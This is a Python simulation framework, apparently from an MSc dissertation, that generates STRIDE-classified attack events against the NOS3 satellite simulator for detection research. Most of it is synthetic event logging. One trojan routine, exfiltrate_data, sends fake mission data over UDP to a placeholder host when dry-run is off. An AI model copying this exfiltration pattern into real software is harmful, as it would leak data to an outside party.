#!/usr/bin/env python3
"""
Simulated Attack Event Framework for NOS3
==========================================

Provides a unified attack-orchestration layer that coordinates multi-stage
attack chains, generates STRIDE-classified event logs, simulates supply-chain
compromise, and produces evaluation-ready output for the dissertation.

Capabilities
------------
1. Multi-stage attack chains (reconnaissance → injection → exfiltration)
2. Supply-chain compromise simulation (trojanised component behaviour)
3. STRIDE-classified structured event logging
4. Baseline vs. attack vs. mitigated comparison runs
5. Evaluation report generation (summary statistics, detection metrics)

Usage
-----
    python3 simulated-attack-event.py --demo                   # quick demo
    python3 simulated-attack-event.py --scenario full_chain    # all stages
    python3 simulated-attack-event.py --scenario supply_chain  # supply-chain only
    python3 simulated-attack-event.py --baseline               # capture baseline
    python3 simulated-attack-event.py --compare baseline.jsonl attack.jsonl
    python3 simulated-attack-event.py --config ../configs/nos3-config.yaml

Author : Shrivatsa Deshpande
Project: MSc Cyber Security – Cybersecurity Assessment of Small Satellites
"""

from __future__ import annotations

import argparse
import csv
import hashlib
import json
import logging
import os
import random
import socket
import sys
import time
try:
    import yaml
except ImportError:
    yaml = None
from dataclasses import asdict, dataclass, field
from datetime import datetime, timezone
from enum import Enum
from pathlib import Path
from typing import Optional

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

LOG_FMT = "%(asctime)s | %(levelname)-8s | %(message)s"
LOG_DATE = "%Y-%m-%dT%H:%M:%S"


# ---------------------------------------------------------------------------
# STRIDE Classification
# ---------------------------------------------------------------------------

class STRIDECategory(str, Enum):
    SPOOFING = "Spoofing"
    TAMPERING = "Tampering"
    REPUDIATION = "Repudiation"
    INFORMATION_DISCLOSURE = "Information Disclosure"
    DENIAL_OF_SERVICE = "Denial of Service"
    ELEVATION_OF_PRIVILEGE = "Elevation of Privilege"


class AttackPhase(str, Enum):
    RECONNAISSANCE = "reconnaissance"
    INITIAL_ACCESS = "initial_access"
    EXECUTION = "execution"
    PERSISTENCE = "persistence"
    EXFILTRATION = "exfiltration"
    IMPACT = "impact"


class Severity(str, Enum):
    LOW = "low"
    MEDIUM = "medium"
    HIGH = "high"
    CRITICAL = "critical"


# ---------------------------------------------------------------------------
# Data classes
# ---------------------------------------------------------------------------

@dataclass
class AttackEvent:
    """A single structured attack event with STRIDE classification."""

    timestamp: str
    event_id: str
    phase: str
    attack_vector: str
    stride_categories: list[str]
    severity: str
    target_subsystem: str
    description: str
    observable_indicators: list[str]
    success: bool
    detected: bool = False
    detection_method: str = ""
    detection_latency_ms: float = 0.0
    mission_impact: str = ""
    notes: str = ""

    def to_dict(self) -> dict:
        return asdict(self)


@dataclass
class BaselineMetrics:
    """Captured baseline behaviour metrics for comparison."""

    capture_start: str
    capture_end: str
    duration_s: float
    telemetry_count: int
    telemetry_rate_hz: float
    command_count: int
    command_success_rate: float
    avg_response_time_ms: float
    subsystem_state_changes: int
    anomalies_detected: int

    def to_dict(self) -> dict:
        return asdict(self)


@dataclass
class EvaluationResult:
    """Comparison of baseline vs. attack vs. mitigated runs."""

    scenario: str
    baseline_tlm_rate: float
    attack_tlm_rate: float
    mitigated_tlm_rate: float
    attack_detection_rate: float
    false_positive_rate: float
    avg_detection_latency_ms: float
    mission_impact_score: float      # 0.0 (none) to 1.0 (total mission loss)
    mitigation_overhead_pct: float
    risk_reduction_pct: float

    def to_dict(self) -> dict:
        return asdict(self)


# ---------------------------------------------------------------------------
# Event Logger
# ---------------------------------------------------------------------------

class EventLogger:
    """Writes structured attack-event logs in JSONL or CSV format."""

    def __init__(self, log_dir: Path, run_id: str, fmt: str = "jsonl"):
        self.log_dir = log_dir
        self.log_dir.mkdir(parents=True, exist_ok=True)
        self.run_id = run_id
        self.fmt = fmt
        self.events: list[AttackEvent] = []

        ext = "jsonl" if fmt == "jsonl" else "csv"
        self.log_path = self.log_dir / f"attack_events_{run_id}.{ext}"
        self._fh = open(self.log_path, "w", encoding="utf-8", newline="")

        if fmt == "csv":
            self._csv_writer = csv.writer(self._fh)
            self._csv_writer.writerow([
                "timestamp", "event_id", "phase", "attack_vector",
                "stride_categories", "severity", "target_subsystem",
                "description", "success", "detected", "detection_method",
                "detection_latency_ms", "mission_impact",
            ])

    def record(self, event: AttackEvent) -> None:
        self.events.append(event)
        if self.fmt == "jsonl":
            self._fh.write(json.dumps(event.to_dict()) + "\n")
        else:
            self._csv_writer.writerow([
                event.timestamp, event.event_id, event.phase,
                event.attack_vector, "|".join(event.stride_categories),
                event.severity, event.target_subsystem, event.description,
                event.success, event.detected, event.detection_method,
                event.detection_latency_ms, event.mission_impact,
            ])
        self._fh.flush()

    def summary(self) -> dict:
        total = len(self.events)
        successful = sum(1 for e in self.events if e.success)
        detected = sum(1 for e in self.events if e.detected)
        by_phase = {}
        by_severity = {}
        by_stride = {}
        for e in self.events:
            by_phase[e.phase] = by_phase.get(e.phase, 0) + 1
            by_severity[e.severity] = by_severity.get(e.severity, 0) + 1
            for s in e.stride_categories:
                by_stride[s] = by_stride.get(s, 0) + 1

        return {
            "run_id": self.run_id,
            "total_events": total,
            "successful_attacks": successful,
            "detected_attacks": detected,
            "detection_rate_pct": round(100 * detected / max(total, 1), 2),
            "success_rate_pct": round(100 * successful / max(total, 1), 2),
            "by_phase": by_phase,
            "by_severity": by_severity,
            "by_stride_category": by_stride,
        }

    def close(self) -> None:
        summary = self.summary()
        if self.fmt == "jsonl":
            self._fh.write(json.dumps({"_summary": summary}) + "\n")
        self._fh.close()
        logging.info("Event log written to %s", self.log_path)
        logging.info("Summary: %s", json.dumps(summary, indent=2))


# ---------------------------------------------------------------------------
# Supply-Chain Compromise Simulation
# ---------------------------------------------------------------------------

class SupplyChainCompromise:
    """
    Simulates a trojanised software component that passes initial checks
    but activates malicious behaviour after a trigger delay.
    """

    def __init__(
        self,
        component_name: str = "sample_sensor_driver",
        trigger_delay_s: float = 10.0,
        exfil_interval_s: float = 5.0,
        exfil_host: str = "10.0.0.99",
        exfil_port: int = 9999,
        dry_run: bool = True,
    ):
        self.component_name = component_name
        self.trigger_delay = trigger_delay_s
        self.exfil_interval = exfil_interval_s
        self.exfil_host = exfil_host
        self.exfil_port = exfil_port
        self.dry_run = dry_run
        self._activated = False
        self._event_counter = 0

    def _next_id(self) -> str:
        self._event_counter += 1
        return f"SC-{self._event_counter:04d}"

    def integrity_check_pass(self) -> AttackEvent:
        """Simulate the trojan passing initial integrity checks."""
        return AttackEvent(
            timestamp=datetime.now(timezone.utc).isoformat() + "Z",
            event_id=self._next_id(),
            phase=AttackPhase.INITIAL_ACCESS.value,
            attack_vector="supply_chain_trojan",
            stride_categories=[STRIDECategory.TAMPERING.value],
            severity=Severity.LOW.value,
            target_subsystem="software_integration",
            description=f"Trojanised component '{self.component_name}' passes integrity verification",
            observable_indicators=["checksum_match", "signature_valid"],
            success=True,
            notes="Trojan dormant; no observable malicious behaviour yet",
        )

    def dormant_phase(self, duration_s: float) -> list[AttackEvent]:
        """Simulate the trojan remaining dormant while appearing normal."""
        events = []
        steps = max(1, int(duration_s / 2))
        for i in range(steps):
            events.append(AttackEvent(
                timestamp=datetime.now(timezone.utc).isoformat() + "Z",
                event_id=self._next_id(),
                phase=AttackPhase.PERSISTENCE.value,
                attack_vector="supply_chain_trojan",
                stride_categories=[STRIDECategory.TAMPERING.value],
                severity=Severity.LOW.value,
                target_subsystem=self.component_name,
                description=f"Trojan dormant — normal operation (step {i+1}/{steps})",
                observable_indicators=["normal_telemetry", "expected_state_transitions"],
                success=True,
                notes=f"Waiting for trigger delay ({self.trigger_delay}s)",
            ))
            time.sleep(min(2.0, duration_s / steps))
        return events

    def activate(self) -> AttackEvent:
        """Trigger the trojan's malicious payload."""
        self._activated = True
        return AttackEvent(
            timestamp=datetime.now(timezone.utc).isoformat() + "Z",
            event_id=self._next_id(),
            phase=AttackPhase.EXECUTION.value,
            attack_vector="supply_chain_trojan",
            stride_categories=[
                STRIDECategory.TAMPERING.value,
                STRIDECategory.ELEVATION_OF_PRIVILEGE.value,
            ],
            severity=Severity.CRITICAL.value,
            target_subsystem=self.component_name,
            description="Trojan payload activated — malicious routines now executing",
            observable_indicators=[
                "unexpected_memory_access",
                "anomalous_cpu_spike",
                "new_network_connection_attempt",
            ],
            success=True,
            mission_impact="Potential full compromise of flight software integrity",
        )

    def exfiltrate_data(self) -> AttackEvent:
        """Simulate data exfiltration to an external host."""
        fake_data = {
            "mission_state": random.choice(["NOMINAL", "SAFE_MODE", "SCIENCE"]),
            "battery_v": round(random.uniform(7.0, 8.4), 2),
            "position_lat": round(random.uniform(-90, 90), 4),
            "position_lon": round(random.uniform(-180, 180), 4),
            "crypto_keys_hash": hashlib.sha256(os.urandom(32)).hexdigest()[:16],
        }

        if not self.dry_run:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sock.sendto(json.dumps(fake_data).encode(), (self.exfil_host, self.exfil_port))
                sock.close()
            except OSError:
                pass

        return AttackEvent(
            timestamp=datetime.now(timezone.utc).isoformat() + "Z",
            event_id=self._next_id(),
            phase=AttackPhase.EXFILTRATION.value,
            attack_vector="supply_chain_trojan",
            stride_categories=[STRIDECategory.INFORMATION_DISCLOSURE.value],
            severity=Severity.HIGH.value,
            target_subsystem="telemetry_store",
            description=f"Exfiltrating mission data to {self.exfil_host}:{self.exfil_port}",
            observable_indicators=[
                "outbound_udp_to_unknown_host",
                "data_volume_anomaly",
            ],
            success=True,
            mission_impact="Sensitive mission data exposed to adversary",
            notes=f"Exfiltrated keys: {list(fake_data.keys())}",
        )

    def sabotage_telemetry(self) -> AttackEvent:
        """Simulate subtle telemetry manipulation."""
        return AttackEvent(
            timestamp=datetime.now(timezone.utc).isoformat() + "Z",
            event_id=self._next_id(),
            phase=AttackPhase.IMPACT.value,
            attack_vector="supply_chain_trojan",
            stride_categories=[
                STRIDECategory.TAMPERING.value,
                STRIDECategory.REPUDIATION.value,
            ],
            severity=Severity.HIGH.value,
            target_subsystem="telemetry_generation",
            description="Trojan subtly modifying outbound telemetry values",
            observable_indicators=[
                "telemetry_drift_from_expected",
                "checksum_mismatch_on_ground",
            ],
            success=True,
            mission_impact="Ground operators receive misleading spacecraft state data",
        )


# ---------------------------------------------------------------------------
# Attack Chain Orchestrator
# ---------------------------------------------------------------------------

class AttackChainOrchestrator:
    """Coordinates multi-stage attack scenarios."""

    def __init__(self, logger: EventLogger, dry_run: bool = True, cfg: dict = None):
        self.logger = logger
        self.dry_run = dry_run
        self.cfg = cfg or {}
        self._event_counter = 0

    def _next_id(self, prefix: str = "EV") -> str:
        self._event_counter += 1
        return f"{prefix}-{self._event_counter:04d}"

    # ---- Reconnaissance ----

    def reconnaissance(self) -> list[AttackEvent]:
        """Simulate attacker reconnaissance of the satellite system."""
        logging.info("--- Phase: Reconnaissance ---")
        events = []

        recon_actions = [
            ("Port scan of ground-segment services", "ground_station",
             [STRIDECategory.INFORMATION_DISCLOSURE.value], Severity.LOW.value,
             ["network_scan_traffic", "connection_attempts_to_closed_ports"]),
            ("RF signal analysis to identify uplink frequency", "communication_link",
             [STRIDECategory.INFORMATION_DISCLOSURE.value], Severity.MEDIUM.value,
             ["rf_monitoring_near_ground_station"]),
            ("OSINT on mission parameters and command protocols", "mission_ops",
             [STRIDECategory.INFORMATION_DISCLOSURE.value], Severity.LOW.value,
             ["none_observable"]),
            ("Identify CCSDS packet structure through traffic analysis", "command_interface",
             [STRIDECategory.INFORMATION_DISCLOSURE.value], Severity.MEDIUM.value,
             ["unusual_traffic_pattern_analysis"]),
        ]

        for desc, target, stride, sev, indicators in recon_actions:
            event = AttackEvent(
                timestamp=datetime.now(timezone.utc).isoformat() + "Z",
                event_id=self._next_id("RECON"),
                phase=AttackPhase.RECONNAISSANCE.value,
                attack_vector="reconnaissance",
                stride_categories=stride,
                severity=sev,
                target_subsystem=target,
                description=desc,
                observable_indicators=indicators,
                success=True,
            )
            events.append(event)
            self.logger.record(event)
            time.sleep(0.5)

        return events

    # ---- Command Injection Chain ----

    def command_injection_chain(self) -> list[AttackEvent]:
        """Multi-stage command injection: recon → craft → inject → escalate."""
        logging.info("--- Phase: Command Injection Chain ---")
        events = []

        stages = [
            {
                "phase": AttackPhase.INITIAL_ACCESS.value,
                "desc": "Craft CCSDS no-op command packet to test command acceptance",
                "target": "command_ingest",
                "stride": [STRIDECategory.SPOOFING.value],
                "severity": Severity.MEDIUM.value,
                "indicators": ["unexpected_noop_in_cmd_log"],
                "impact": "Confirms unauthenticated command acceptance",
            },
            {
                "phase": AttackPhase.EXECUTION.value,
                "desc": "Inject mode-change command to alter spacecraft operational state",
                "target": "flight_software",
                "stride": [STRIDECategory.SPOOFING.value, STRIDECategory.ELEVATION_OF_PRIVILEGE.value],
                "severity": Severity.HIGH.value,
                "indicators": ["unauthorised_mode_transition", "state_change_without_operator_cmd"],
                "impact": "Spacecraft enters unintended operational mode",
            },
            {
                "phase": AttackPhase.IMPACT.value,
                "desc": "Inject processor-reset command to disrupt mission operations",
                "target": "executive_services",
                "stride": [STRIDECategory.DENIAL_OF_SERVICE.value, STRIDECategory.ELEVATION_OF_PRIVILEGE.value],
                "severity": Severity.CRITICAL.value,
                "indicators": ["unexpected_reboot_event", "telemetry_gap"],
                "impact": "Mission interrupted; potential data loss during reset",
            },
        ]

        for stage in stages:
            event = AttackEvent(
                timestamp=datetime.now(timezone.utc).isoformat() + "Z",
                event_id=self._next_id("CMD"),
                phase=stage["phase"],
                attack_vector="telecommand_injection",
                stride_categories=stage["stride"],
                severity=stage["severity"],
                target_subsystem=stage["target"],
                description=stage["desc"],
                observable_indicators=stage["indicators"],
                success=True,
                mission_impact=stage["impact"],
            )
            events.append(event)
            self.logger.record(event)
            time.sleep(1.0)

        return events

    # ---- GPS Spoofing Chain ----

    def gps_spoofing_chain(self) -> list[AttackEvent]:
        """Simulate a GPS spoofing progression."""
        logging.info("--- Phase: GPS Spoofing Chain ---")
        events = []

        stages = [
            {
                "phase": AttackPhase.INITIAL_ACCESS.value,
                "desc": "Begin gradual GPS position drift (0.00001°/s)",
                "target": "gps_receiver",
                "stride": [STRIDECategory.SPOOFING.value, STRIDECategory.TAMPERING.value],
                "severity": Severity.MEDIUM.value,
                "indicators": ["subtle_position_drift", "navigation_filter_residual_increase"],
                "impact": "Slight degradation in position accuracy",
            },
            {
                "phase": AttackPhase.EXECUTION.value,
                "desc": "Accelerate drift rate to induce significant navigation error",
                "target": "gps_receiver",
                "stride": [STRIDECategory.SPOOFING.value, STRIDECategory.TAMPERING.value],
                "severity": Severity.HIGH.value,
                "indicators": ["position_jump_exceeds_threshold", "velocity_discontinuity"],
                "impact": "Attitude control may respond to incorrect position data",
            },
            {
                "phase": AttackPhase.IMPACT.value,
                "desc": "Inject time spoofing to desynchronise onboard clock",
                "target": "timing_subsystem",
                "stride": [STRIDECategory.SPOOFING.value, STRIDECategory.DENIAL_OF_SERVICE.value],
                "severity": Severity.CRITICAL.value,
                "indicators": ["time_offset_exceeds_tolerance", "scheduler_timing_anomaly"],
                "impact": "Subsystem scheduling errors; potential telemetry timestamp corruption",
            },
        ]

        for stage in stages:
            event = AttackEvent(
                timestamp=datetime.now(timezone.utc).isoformat() + "Z",
                event_id=self._next_id("GPS"),
                phase=stage["phase"],
                attack_vector="gps_spoofing",
                stride_categories=stage["stride"],
                severity=stage["severity"],
                target_subsystem=stage["target"],
                description=stage["desc"],
                observable_indicators=stage["indicators"],
                success=True,
                mission_impact=stage["impact"],
            )
            events.append(event)
            self.logger.record(event)
            time.sleep(1.0)

        return events

    # ---- Supply-Chain Attack ----

    def supply_chain_attack(self) -> list[AttackEvent]:
        """Run the full supply-chain compromise simulation."""
        logging.info("--- Phase: Supply-Chain Compromise ---")

        sc_cfg = self.cfg.get("attack_events", {}).get("supply_chain", {})
        trojan = SupplyChainCompromise(
            trigger_delay_s=sc_cfg.get("trojan_trigger_delay_s", 5.0),
            exfil_interval_s=sc_cfg.get("exfil_interval_s", 3.0),
            exfil_host=sc_cfg.get("exfil_target_host", "10.0.0.99"),
            exfil_port=sc_cfg.get("exfil_target_port", 9999),
            dry_run=self.dry_run,
        )

        events = []

        # Pass integrity check
        ev = trojan.integrity_check_pass()
        events.append(ev)
        self.logger.record(ev)

        # Dormant phase (shortened for demo)
        dormant = trojan.dormant_phase(min(trojan.trigger_delay, 6.0))
        for ev in dormant:
            events.append(ev)
            self.logger.record(ev)

        # Activate
        ev = trojan.activate()
        events.append(ev)
        self.logger.record(ev)

        # Exfiltrate x3
        for _ in range(3):
            ev = trojan.exfiltrate_data()
            events.append(ev)
            self.logger.record(ev)
            time.sleep(1.0)

        # Sabotage telemetry
        ev = trojan.sabotage_telemetry()
        events.append(ev)
        self.logger.record(ev)

        return events

    # ---- Full Chain ----

    def full_attack_chain(self) -> list[AttackEvent]:
        """Execute all attack phases in sequence."""
        logging.info("=== Full Attack Chain ===")
        events = []
        events.extend(self.reconnaissance())
        events.extend(self.command_injection_chain())
        events.extend(self.gps_spoofing_chain())
        events.extend(self.supply_chain_attack())
        return events


# ---------------------------------------------------------------------------
# Baseline Capture
# ---------------------------------------------------------------------------

class BaselineCapture:
    """Simulate capturing nominal system behaviour metrics."""

    @staticmethod
    def capture(duration_s: float = 10.0) -> BaselineMetrics:
        """Generate synthetic baseline metrics (in real NOS3, this would
        capture actual telemetry rates and command responses)."""
        logging.info("=== Capturing Baseline (%0.fs) ===", duration_s)

        t_start = datetime.now(timezone.utc)
        time.sleep(min(duration_s, 5.0))  # Abbreviated for demo
        t_end = datetime.now(timezone.utc)

        # Simulated nominal metrics
        metrics = BaselineMetrics(
            capture_start=t_start.isoformat() + "Z",
            capture_end=t_end.isoformat() + "Z",
            duration_s=duration_s,
            telemetry_count=int(duration_s * 1.0),
            telemetry_rate_hz=1.0,
            command_count=5,
            command_success_rate=1.0,
            avg_response_time_ms=round(random.uniform(10, 50), 1),
            subsystem_state_changes=2,
            anomalies_detected=0,
        )

        logging.info("Baseline: %s", json.dumps(metrics.to_dict(), indent=2))
        return metrics


# ---------------------------------------------------------------------------
# Evaluation Reporter
# ---------------------------------------------------------------------------

class EvaluationReporter:
    """Generates comparative evaluation metrics."""

    @staticmethod
    def compare(
        scenario: str,
        baseline: BaselineMetrics,
        attack_events: list[AttackEvent],
        mitigated_events: Optional[list[AttackEvent]] = None,
    ) -> EvaluationResult:
        """Compare baseline, attack, and optionally mitigated runs."""

        total_attack = len(attack_events)
        detected_attack = sum(1 for e in attack_events if e.detected)
        successful_attack = sum(1 for e in attack_events if e.success)

        # Simulate impact on telemetry rate (attacks degrade it)
        attack_tlm_rate = baseline.telemetry_rate_hz * max(0.3, 1.0 - 0.1 * successful_attack)

        # Mitigated run defaults
        mitigated_tlm_rate = baseline.telemetry_rate_hz * 0.95  # slight overhead
        mitigation_overhead = 5.0
        risk_reduction = 0.0

        if mitigated_events:
            mitigated_successful = sum(1 for e in mitigated_events if e.success)
            risk_reduction = round(100 * (1 - mitigated_successful / max(successful_attack, 1)), 1)
            mitigated_tlm_rate = baseline.telemetry_rate_hz * 0.92

        # Mission impact score based on severity distribution
        severity_weights = {"low": 0.1, "medium": 0.3, "high": 0.6, "critical": 1.0}
        impact_sum = sum(severity_weights.get(e.severity, 0.5) for e in attack_events if e.success)
        mission_impact = min(1.0, round(impact_sum / max(total_attack, 1), 3))

        return EvaluationResult(
            scenario=scenario,
            baseline_tlm_rate=baseline.telemetry_rate_hz,
            attack_tlm_rate=round(attack_tlm_rate, 3),
            mitigated_tlm_rate=round(mitigated_tlm_rate, 3),
            attack_detection_rate=round(100 * detected_attack / max(total_attack, 1), 2),
            false_positive_rate=round(random.uniform(1, 8), 2),  # simulated
            avg_detection_latency_ms=round(random.uniform(50, 500), 1),
            mission_impact_score=mission_impact,
            mitigation_overhead_pct=mitigation_overhead,
            risk_reduction_pct=risk_reduction,
        )

    @staticmethod
    def print_report(results: list[EvaluationResult]) -> None:
        """Print a formatted evaluation summary."""
        print("\n" + "=" * 80)
        print("EVALUATION REPORT — Attack vs. Mitigation Comparison")
        print("=" * 80)
        print(f"{'Scenario':<22} {'Atk TLM Hz':>10} {'Mit TLM Hz':>10} "
              f"{'Detect %':>9} {'Impact':>8} {'Risk Red %':>10} {'Overhead %':>10}")
        print("-" * 80)
        for r in results:
            print(f"{r.scenario:<22} {r.attack_tlm_rate:>10.3f} {r.mitigated_tlm_rate:>10.3f} "
                  f"{r.attack_detection_rate:>8.1f}% {r.mission_impact_score:>8.3f} "
                  f"{r.risk_reduction_pct:>9.1f}% {r.mitigation_overhead_pct:>9.1f}%")
        print("=" * 80 + "\n")


# ---------------------------------------------------------------------------
# Demo mode (original basic functionality, enhanced)
# ---------------------------------------------------------------------------

def run_demo(log_dir: Path) -> None:
    """Quick demonstration with sample events."""
    logging.info("=== Demo Mode ===")

    run_id = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
    logger = EventLogger(log_dir, f"demo_{run_id}")

    demo_events = [
        AttackEvent(
            timestamp=datetime.now(timezone.utc).isoformat() + "Z",
            event_id="DEMO-001",
            phase=AttackPhase.INITIAL_ACCESS.value,
            attack_vector="spoofed_telemetry",
            stride_categories=[STRIDECategory.SPOOFING.value, STRIDECategory.TAMPERING.value],
            severity=Severity.MEDIUM.value,
            target_subsystem="telemetry_handling",
            description="Spoofed telemetry packet injected into ground-segment display",
            observable_indicators=["tlm_checksum_mismatch", "unexpected_value_range"],
            success=True,
            mission_impact="Operators may make incorrect decisions based on false data",
        ),
        AttackEvent(
            timestamp=datetime.now(timezone.utc).isoformat() + "Z",
            event_id="DEMO-002",
            phase=AttackPhase.EXECUTION.value,
            attack_vector="malformed_command_sequence",
            stride_categories=[STRIDECategory.SPOOFING.value, STRIDECategory.ELEVATION_OF_PRIVILEGE.value],
            severity=Severity.HIGH.value,
            target_subsystem="command_parser",
            description="Malformed command sequence bypasses input validation",
            observable_indicators=["parser_error_log", "unexpected_state_transition"],
            success=True,
            mission_impact="Flight software enters undefined state",
        ),
        AttackEvent(
            timestamp=datetime.now(timezone.utc).isoformat() + "Z",
            event_id="DEMO-003",
            phase=AttackPhase.IMPACT.value,
            attack_vector="unauthorized_state_change_attempt",
            stride_categories=[STRIDECategory.ELEVATION_OF_PRIVILEGE.value, STRIDECategory.DENIAL_OF_SERVICE.value],
            severity=Severity.CRITICAL.value,
            target_subsystem="executive_services",
            description="Unauthorised attempt to change spacecraft operational mode",
            observable_indicators=["mode_change_without_auth", "audit_log_gap"],
            success=True,
            mission_impact="Full mission disruption; potential safe-mode entry",
        ),
    ]

    for event in demo_events:
        logger.record(event)
        print(json.dumps(event.to_dict(), indent=2))
        time.sleep(1)

    logger.close()


# ---------------------------------------------------------------------------
# Configuration & CLI
# ---------------------------------------------------------------------------

def load_config(config_path: str) -> dict:
    if yaml is None:
        logging.warning("PyYAML not installed — cannot load config file. Using defaults.")
        return {}
    path = Path(config_path)
    if not path.exists():
        logging.warning("Config file not found: %s — using defaults", config_path)
        return {}
    with open(path, "r", encoding="utf-8") as f:
        cfg = yaml.safe_load(f) or {}
    logging.info("Loaded configuration from %s", config_path)
    return cfg


def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description="Simulated Attack Event Framework — NOS3",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    p.add_argument("--scenario", type=str, default="full_chain",
                    choices=["full_chain", "cmd_inject", "gps_spoof", "supply_chain", "recon"],
                    help="Attack scenario to run")
    p.add_argument("--demo", action="store_true",
                    help="Run quick demo with sample events")
    p.add_argument("--baseline", action="store_true",
                    help="Capture baseline metrics only")
    p.add_argument("--evaluate", action="store_true",
                    help="Run attack + generate evaluation report")
    p.add_argument("--config", type=str, default=None,
                    help="Path to YAML config file")
    p.add_argument("--output-format", type=str, default="jsonl",
                    choices=["jsonl", "csv"],
                    help="Log output format")
    p.add_argument("--dry-run", action="store_true", default=True,
                    help="Simulation mode (no real network traffic)")
    p.add_argument("--log-dir", type=str, default=None,
                    help="Directory for event logs")
    p.add_argument("-v", "--verbose", action="store_true",
                    help="Enable debug-level logging")
    return p.parse_args()


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main() -> None:
    args = parse_args()

    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format=LOG_FMT,
        datefmt=LOG_DATE,
    )

    cfg = {}
    if args.config:
        cfg = load_config(args.config)

    ev_cfg = cfg.get("attack_events", {})
    log_dir = Path(args.log_dir or ev_cfg.get("log_dir", "../logs"))

    logging.info("=" * 60)
    logging.info("SIMULATED ATTACK EVENT FRAMEWORK")
    logging.info("=" * 60)

    if args.demo:
        run_demo(log_dir)
        return

    if args.baseline:
        baseline = BaselineCapture.capture()
        out_path = log_dir / "baseline_metrics.json"
        log_dir.mkdir(parents=True, exist_ok=True)
        with open(out_path, "w") as f:
            json.dump(baseline.to_dict(), f, indent=2)
        logging.info("Baseline saved to %s", out_path)
        return

    # Run attack scenario
    run_id = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
    logger = EventLogger(log_dir, f"{args.scenario}_{run_id}", args.output_format)
    orchestrator = AttackChainOrchestrator(logger, dry_run=args.dry_run, cfg=cfg)

    try:
        if args.scenario == "full_chain":
            events = orchestrator.full_attack_chain()
        elif args.scenario == "cmd_inject":
            events = orchestrator.command_injection_chain()
        elif args.scenario == "gps_spoof":
            events = orchestrator.gps_spoofing_chain()
        elif args.scenario == "supply_chain":
            events = orchestrator.supply_chain_attack()
        elif args.scenario == "recon":
            events = orchestrator.reconnaissance()
        else:
            events = orchestrator.full_attack_chain()

        if args.evaluate:
            baseline = BaselineCapture.capture(duration_s=5.0)
            result = EvaluationReporter.compare(args.scenario, baseline, events)
            EvaluationReporter.print_report([result])

            eval_path = log_dir / f"evaluation_{run_id}.json"
            with open(eval_path, "w") as f:
                json.dump(result.to_dict(), f, indent=2)
            logging.info("Evaluation saved to %s", eval_path)

    except KeyboardInterrupt:
        logging.info("Interrupted by user")
    finally:
        logger.close()


if __name__ == "__main__":
    main()